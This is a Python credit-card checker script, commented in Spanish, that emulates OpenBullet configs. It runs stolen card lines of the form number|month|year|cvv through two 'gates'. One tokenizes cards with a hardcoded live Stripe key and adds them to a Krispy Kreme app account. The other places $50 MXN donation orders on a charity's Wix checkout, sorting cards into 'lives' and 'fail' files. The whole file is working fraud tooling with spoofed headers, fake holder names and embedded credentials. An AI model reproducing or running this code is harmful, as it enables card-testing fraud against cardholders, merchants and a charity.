#!/usr/bin/env python3
from datetime import datetime
import json
import os
import uuid
import requests


def parse_lr(source, left, right):
    """Emula la función PARSE LR de OpenBullet / SilverBullet."""
    try:
        start = source.index(left) + len(left)
        end = source.index(right, start)
        return source[start:end]
    except ValueError:
        return ""


def parse_json_key(data, target_key):
    """Emula la función PARSE JSON recursiva por clave."""
    if isinstance(data, dict):
        if target_key in data:
            return data[target_key]
        for v in data.values():
            res = parse_json_key(v, target_key)
            if res is not None:
                return res
    elif isinstance(data, list):
        for item in data:
            res = parse_json_key(item, target_key)
            if res is not None:
                return res
    return None


def procesar_gate_stripe_api(correo, password, linea_cc, lives_file, fail_file):
    """Gate 1: Lógica exacta de v2.py (Stripe Tokens + Krispy Kreme)."""
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = cc_partes[1]
        yyyy = cc_partes[2]
        ccv = cc_partes[3]
    except IndexError:
        return False, "Formato incorrecto en la línea de tarjeta"

    ultimos_4 = cc[-4:]
    timestamp_str = datetime.now().strftime("%Y-%m-%dT%H:%M:%S")

    signature = "536d78c71f0010d53a48beb0d6935c47"
    credential_pwd = (
        "JN84D5Gvhn946voUKVivpiPKZKjpvK0qPSVo/A285gNDM+OuHRnV/+"
        "HyiRIQGmy67lleTpPG7M35VJe15FLrZA=="
    )

    session = requests.Session()

    stripe_url = "https://api.stripe.com/v1/tokens"
    stripe_headers = {
        "Host": "api.stripe.com",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept-Encoding": "gzip, deflate, br",
        "Stripe-Version": "2020-08-27",
        "User-Agent": "KrispyKreme/1 CFNetwork/3826.500.111.2.2 Darwin/24.4.0",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "Accept-Language": "es-MX,es-419;q=0.9,es;q=0.8",
        "X-Stripe-User-Agent": '{"type":"iPad11,6","os_version":"18.4","bindings_version":"24.14.0","vendor_identifier":"3B576E16-E88C-4CBC-A3A0-E0490F33025C","lang":"objective-c","model":"iPad"}',
        "Authorization": "Bearer pk_live_51OjVj8FXiwuOsp7TTDvOZMPwEf81Jf8vmLt0pj9Mip3RcjHQIMyV4FIV9UKdIKY9WBY0GiFd1Oo2NY4Dpd0L3VrR00XBj375RZ",
    }
    stripe_payload = f"card[cvc]={ccv}&card[exp_month]={mm}&card[exp_year]={yyyy}&card[name]=Juan%20Perez&card[number]={cc}&payment_user_agent=stripe-ios/24.14.0%3B%20variant.payments-ui%3B%20STPPaymentCardTextField"

    try:
        resp_stripe = session.post(stripe_url, headers=stripe_headers, data=stripe_payload, timeout=15)
        stripe_json = resp_stripe.json()
        card_token_id = stripe_json.get("id")
        if not card_token_id:
            error_msg = stripe_json.get("error", {}).get("message", "Error al generar token en Stripe")
            return False, error_msg
    except Exception as e:
        return False, f"Excepción en Stripe: {e}"

    krispy_url = "https://krispykreme.adomicil.io/Payment/Card/Add"
    krispy_payload = {
        "Data": {
            "Card": {
                "CardIsCredit": True,
                "CardNoExt": "",
                "CardStreet": "",
                "CardExpirationYear": yyyy,
                "DeviceId": card_token_id,
                "CardLast4": ultimos_4,
                "CardExpirationMonth": mm,
                "CardPhone": "2481709250",
                "CardNoInt": "",
                "CardZipCode": "",
                "CardEmail": correo,
                "CardNeighborhood": "",
                "CardToken": card_token_id,
                "CardMunicipality": "",
                "CardBankName": "Jpmorgan Chase Bank N.A.",
                "CardBrand": "visa",
                "CardHolderName": "Juan Perez",
                "Cardcvv": ccv,
            }
        },
        "Auth": {
            "CredentialPlatform": "mail",
            "Signature": signature,
            "CredentialData": correo,
            "CredentialPwd": credential_pwd,
            "Timestamp": timestamp_str,
            "CredentialLogin": correo,
        },
    }
    krispy_headers = {
        "Host": "krispykreme.adomicil.io",
        "Content-Type": "application/json; charset=UTF-8",
        "x-language": "es",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "Accept-Language": "es-MX,es-419;q=0.9,es;q=0.8",
        "User-Agent": "KrispyKreme/1 CFNetwork/3826.500.111.2.2 Darwin/24.4.0",
    }

    try:
        resp_krispy = session.post(
            krispy_url,
            headers=krispy_headers,
            data=json.dumps(krispy_payload),
            timeout=15,
        )
        krispy_json = resp_krispy.json()
        response_data = krispy_json.get("Response", {})
        return_code = response_data.get("ReturnCode", 500)
        return_message = response_data.get("ReturnMessage", "Desconocido")

        if return_code == 200 or "exito" in return_message.lower():
            with open(lives_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_API] {linea_cc} | {return_message}\n")
            return True, return_message
        else:
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_API] {linea_cc} | {return_message}\n")
            return False, return_message

    except Exception as e:
        err_msg = f"Error en Krispy Kreme: {e}"
        with open(fail_file, "a", encoding="utf-8") as f:
            f.write(f"[STRIPE_API] {linea_cc} | {err_msg}\n")
        return False, err_msg


def procesar_gate_ecopil(linea_cc, lives_file, fail_file):
    """Gate 2: Lógica exacta de listo ecopili tlg.py (Ecopil Stripe Charged $50 MXN)."""
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = int(cc_partes[1])
        yyyy = int(cc_partes[2])
        ccv = cc_partes[3]
    except (IndexError, ValueError):
        return False, "Formato incorrecto en la línea de tarjeta"

    session = requests.Session()

    try:
        # 1. #get_token
        r1 = session.get(
            "https://www.ecopil.org/_api/v1/access-tokens",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        tokencart = parse_lr(r1.text, '"intId":-666,"accessToken":"', '"},"')
        tokee4444 = parse_lr(r1.text, '"intId":27,"accessToken":"', '"},"')

        # 2. #GET_TOKEN_FINAL
        r2 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts/8b68ca0b-0467-4859-9d7a-4911045c239c/calculate",
            data='{"cartId":"8b68ca0b-0467-4859-9d7a-4911045c239c"}',
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Consistent": "sQrSaQAAAaIegHVb.7cb3358e:5",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.CalculateCart,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            price_verification_token = parse_json_key(r2.json(), "priceVerificationToken") or ""
        except Exception:
            price_verification_token = ""

        # 3. #GEN_TOKEN_CC
        payload_r3 = f'{{"cvv":"{ccv}","creditCard":{{"number":"{cc}","expiration":{{"month":{mm},"year":{yyyy}}},"additionalInformation":{{"holderName":"juan perez lopez"}},"billingAddress":{{}}}}}}'
        r3 = session.post(
            "https://cashier-pci.wixapps.net/_api/payment-gateway-web/tokenize/v2/tokens",
            data=payload_r3,
            headers={
                "Host": "cashier-pci.wixapps.net",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%226979c8f3-3d07-4e4a-af98-f893132d521c%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://cashier-pci.wixapps.net",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://cashier-pci.wixapps.net/card-form?locale=es&providerId=com.stripe&parentOrigin=https%3A%2F%2Fwww.ecopil.org&msid=390faaee-dafd-48eb-a4bc-38baeef05eb0&visitorId=f185bf8d-ff34-4f1b-b0ef-5e035180e55f&siteOwnerId=0a044b16-e087-4261-a5d3-460a61680769",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i",
                "Connection": "keep-alive"
            },
            timeout=20
        )

        # KEYCHECK tras #GEN_TOKEN_CC
        if '{"message":"Unexpected Payments exception","details":{}}' in r3.text or '{"message":"Could not parse JSON","details":{}}' in r3.text:
            msg_fail = "Unexpected Payments exception / Could not parse JSON"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_CHARGED] {linea_cc} | {msg_fail}\n")
            return False, msg_fail

        if '{"token":{"token":"' not in r3.text:
            msg_fail = r3.text[:120] if r3.text else "Error al tokenizar tarjeta"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_CHARGED] {linea_cc} | {msg_fail}\n")
            return False, msg_fail

        token = parse_lr(r3.text, '{"token":{"token":"', '","')

        # 4. #idd2 & #get_visitor_id
        idd2 = str(uuid.uuid4())
        r4 = session.get(
            f"https://www.ecopil.org/_api/v1/access-tokens?cacheBust={idd2}",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            visitor_id2 = parse_json_key(r4.json(), "visitorId") or ""
        except Exception:
            visitor_id2 = ""

        # 5. #GET_NAME
        r5 = session.get(
            "https://randomuser.me/api/?nat=es",
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
                "Pragma": "no-cache",
                "Accept": "*/*"
            },
            timeout=20
        )
        try:
            r5_json = r5.json()
            first = parse_json_key(r5_json, "first") or ""
            last = parse_json_key(r5_json, "last") or ""
        except Exception:
            first, last = "", ""

        # 6. #TOKEN_V2
        payload_r6 = f'{{"details":{{"paymentMethod":"creditCard","billingAddress":{{}},"redirectTarget":"EMBEDDED","installments":1,"card":{{"numberToken":"{token}","securityCodeToken":"{token}","holderName":"edgar lopez","expiryMonth":{mm},"expiryYear":{yyyy}}},"buyerInfo":{{"buyerId":"{visitor_id2}","buyerLanguage":"es"}},"clientInfo":{{"deviceFingerprint":"1fffc3f1c05eca4eb6255ae6ff1d3873"}}}}}}'
        r6 = session.post(
            "https://www.ecopil.org/_api/payment-services-web/payments/v2/payment-details",
            data=payload_r6,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Sec-Ch-Ua-Platform": '"Windows"',
                "Authorization": tokee4444,
                "X-Xsrf-Token": "1795808007|b3EcUGuubvvB",
                "Sec-Ch-Ua": '"Chromium";v="157", "Not-A.Brand";v="99"',
                "Sec-Ch-Ua-Mobile": "?0",
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%2257b37c76-d128-476c-9949-f375e9a198d1%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/checkout?checkoutId=d3ee52e4-2725-4979-9674-d475eadaaf52&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%2526campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        try:
            details_id = parse_json_key(r6.json(), "detailsId") or ""
        except Exception:
            details_id = ""

        # 7. #CARRO_TOKEN
        payload_r7 = '{"cart":{"settings":{"lockGiftCard":true,"lockCouponCode":true},"source":{"channelType":"OTHER_PLATFORM"}},"catalogItems":[{"catalogReference":{"appId":"333b456e-dd48-4d6b-b32b-9fd48d74e163","catalogItemId":"2c882aa1-c6c2-4e62-b524-c300209c357f","options":{"amount":50,"frequency":"ONE_TIME"}},"quantity":1}]}'
        r7 = session.post(
            "https://www.ecopil.org/_api/cart-v2/v2/carts",
            data=payload_r7,
            headers={
                "Host": "www.ecopil.org",
                "X-Wix-Brand": "wix",
                "Authorization": tokencart,
                "Commonconfig": "%7B%22brand%22%3A%22wix%22%2C%22host%22%3A%22VIEWER%22%2C%22BSI%22%3A%224d432572-9526-4dab-b1e7-b4f017dd0b50%7C1%22%2C%22siteRevision%22%3A%223213%22%2C%22renderingFlow%22%3A%22NONE%22%2C%22language%22%3A%22es%22%2C%22locale%22%3A%22es-mx%22%2C%22currency%22%3A%22MXN%22%7D",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
                "X-Wix-Linguist": "es|es-mx|true|390faaee-dafd-48eb-a4bc-38baeef05eb0",
                "Content-Type": "application/json",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.395ab825.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=20
        )
        carrotok = parse_lr(r7.text, '{"id":"', '","createdDate"')

        # 8. #TESTEAR_CC
        payload_r8 = f'{{"cartId":"{carrotok}","priceVerificationToken":"{price_verification_token}","paymentToken":"{details_id}","redirectUrls":{{"errorUrl":"https://www.eorg/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=error","cancelUrl":"https://www.ecopil.org/checkout?checkoutId={carrotok}&successUrl=https%3A%2F%2Fwww.ecopil.org%2Fdonation-thank-you-page%2F%3Forderid%3D%7BorderId%7D%26campaignid%3D2c882aa1-c6c2-4e62-b524-c300209c357f&contentAppId=333b456e-dd48-4d6b-b32b-9fd48d74e163&contentComponentId=da4e05fc-2a03-44f9-aee6-f6398c5a7cb4&disableContinueShopping=true&redirect=cancel","successUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f","pendingUrl":"https://www.ecopil.org/donation-thank-you-page/?orderid={{orderId}}&campaignid=2c882aa1-c6c2-4e62-b524-c300209c357f"}},"savePaymentMethod":false,"delayCapture":false}}'
        r8 = session.post(
            f"https://www.ecopil.org/_api/cart-v2/v2/carts/{carrotok}/place-order",
            data=payload_r8,
            headers={
                "Host": "www.ecopil.org",
                "X-Time-Budget": "30000",
                "X-Wix-Bi-Gateway": "environment=js-sdk,package-name=@wix/auto_sdk_ecom_cart-v-2,method-fqn=wix.ecom.cart.v2.CartService.PlaceOrder,entity=wix.ecom.v2.cart",
                "Authorization": tokee4444,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "X-Wix-Linguist": "es|es-mx|true|2f619a52-6386-4e90-ae3c-dbe41a8e00a4",
                "Content-Type": "application/json",
                "Accept": "*/*",
                "Origin": "https://www.ecopil.org",
                "Sec-Fetch-Site": "same-origin",
                "Sec-Fetch-Mode": "cors",
                "Sec-Fetch-Dest": "empty",
                "Referer": "https://www.ecopil.org/_partials/wix-thunderbolt/dist/clientWorker.9c5468d5.bundle.min.js",
                "Accept-Encoding": "gzip, deflate, br",
                "Accept-Language": "es-419,es;q=0.9",
                "Priority": "u=1, i"
            },
            timeout=30
        )

        # Capturas #description y #completed
        description = None
        completed = None
        try:
            r8_json = r8.json()
            description = parse_json_key(r8_json, "description")
            completed = parse_json_key(r8_json, "completed")
        except Exception:
            pass

        # KEYCHECK final
        if 'description":"Invalid payment status: DECLINED"' in r8.text:
            msg_res = str(description) if description else "Invalid payment status: DECLINED"
            with open(fail_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_CHARGED] {linea_cc} | {msg_res}\n")
            return False, msg_res

        if '"completed":true}' in r8.text or "paymentResponseToken" in r8.text:
            msg_res = f"completed={completed}" if completed is not None else "Approved (paymentResponseToken)"
            if description:
                msg_res += f" | {description}"
            with open(lives_file, "a", encoding="utf-8") as f:
                f.write(f"[STRIPE_CHARGED] {linea_cc} | {msg_res}\n")
            return True, msg_res

        # Respuesta no esperada / otro rechazo
        msg_res = str(description) if description else (r8.text[:120] if r8.text else "Declined / Respuesta desconocida")
        with open(fail_file, "a", encoding="utf-8") as f:
            f.write(f"[STRIPE_CHARGED] {linea_cc} | {msg_res}\n")
        return False, msg_res

    except Exception as e:
        err_msg = f"Error en petición: {e}"
        with open(fail_file, "a", encoding="utf-8") as f:
            f.write(f"[STRIPE_CHARGED] {linea_cc} | {err_msg}\n")
        return False, err_msg
